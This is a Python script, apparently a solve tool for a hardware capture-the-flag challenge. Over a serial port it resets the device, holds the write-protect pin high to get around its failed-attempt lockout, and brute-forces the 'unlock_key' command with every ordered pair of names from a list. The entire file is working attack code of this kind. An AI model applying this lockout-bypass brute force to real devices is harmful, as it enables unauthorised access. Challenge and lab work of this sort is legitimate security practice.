#!/usr/bin/env python3
"""
ch5 WP-static brute: WP -> 3V3, ignore "too_many_failed_attempts", keep sending
every ordered pair (158^2 incl. same-name) and stop only on "unlocked" or a bus fault.

usage:
  python3 wp_brute.py /dev/ttyUSB0 --names names.txt
  python3 wp_brute.py /dev/ttyUSB0 --names names.txt --no-reset --start 12000   # resume same boot
"""

import argparse, re, sys, time
import serial

FAULT = re.compile(
    r"bus_fault|I2C_BUS_FAULT|TRIPPED|password_changed|bus_recovered", re.I
)
UNLOCK = re.compile(r'"status"\s*:\s*"unlocked"', re.I)
T0 = time.monotonic()


def log(fh, s):
    s = f"[{time.monotonic() - T0:9.2f}] {s}"
    print(s)
    fh.write(s + "\n")
    fh.flush()


def read_until_json(ser, timeout):
    """Return lines read until the first JSON-looking line or timeout."""
    out, buf, end = [], b"", time.monotonic() + timeout
    while time.monotonic() < end:
        buf += ser.read(ser.in_waiting or 1)
        while b"\n" in buf:
            raw, buf = buf.split(b"\n", 1)
            l = raw.decode(errors="replace").strip()
            if l:
                out.append(l)
                if "{" in l:
                    return out
    return out


def drain(ser, dur):
    out, end = [], time.monotonic() + dur
    while time.monotonic() < end:
        l = ser.readline().decode(errors="replace").strip()
        if l:
            out.append(l)
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("port")
    ap.add_argument(
        "--names",
        required=True,
        help="real minion list, one per line, in the device's order",
    )
    ap.add_argument("--baud", type=int, default=115200)
    ap.add_argument(
        "--start",
        type=int,
        default=0,
        help="resume index (only valid within the same boot)",
    )
    ap.add_argument("--timeout", type=float, default=1.0, help="max wait per response")
    ap.add_argument(
        "--idle", type=float, default=25.0, help="pre-brute watchdog watch, 0 to skip"
    )
    ap.add_argument("--no-reset", action="store_true")
    a = ap.parse_args()

    names = [n.strip() for n in open(a.names) if n.strip()]
    pairs = [(x, y) for x in names for y in names]  # full ordered space incl. same-name
    fh = open(f"wp_brute_{int(time.time())}.log", "w")
    ser = serial.Serial(a.port, a.baud, timeout=0.05)

    if not a.no_reset:
        ser.dtr = False
        ser.rts = True
        time.sleep(0.15)
        ser.rts = False  # EN pulse, IO0 high
        for l in drain(ser, 4.0):
            log(fh, "<< " + l)
            if FAULT.search(l):
                log(fh, "!! fault at boot")
                return 2

    if a.idle:
        log(fh, f"== idle {a.idle}s watchdog check")
        for l in drain(ser, a.idle):
            log(fh, "<< " + l)
            if FAULT.search(l):
                log(fh, "!! fault while idle -> watchdog catches WP")
                return 2

    log(fh, f"== {len(pairs)} pairs, starting at {a.start}")
    t = time.monotonic()
    for i in range(a.start, len(pairs)):
        x, y = pairs[i]
        ser.write(f"unlock_key {x}-{y}\r\n".encode())
        lines = read_until_json(ser, a.timeout)
        txt = " | ".join(lines)
        fh.write(f"{i} {x}-{y} {txt}\n")
        if UNLOCK.search(txt):
            log(fh, f"** UNLOCKED idx={i} {x}-{y} :: {txt}")
            for l in drain(ser, 1.0):
                log(fh, "<< " + l)
            return 0
        if FAULT.search(txt):
            log(
                fh,
                f"!! fault at idx={i} {x}-{y} :: {txt} (password rerolled, restart from 0)",
            )
            return 2
        if i % 250 == 0:
            r = (i - a.start + 1) / (time.monotonic() - t)
            log(
                fh,
                f".. idx={i}/{len(pairs)} {x}-{y} {r:.1f}/s eta {(len(pairs) - i) / r / 60:.0f}m :: {txt}",
            )

    log(
        fh,
        "== exhausted, no unlock (check names order/list, or validation doesn't run after lock)",
    )
    return 1


if __name__ == "__main__":
    sys.exit(main())
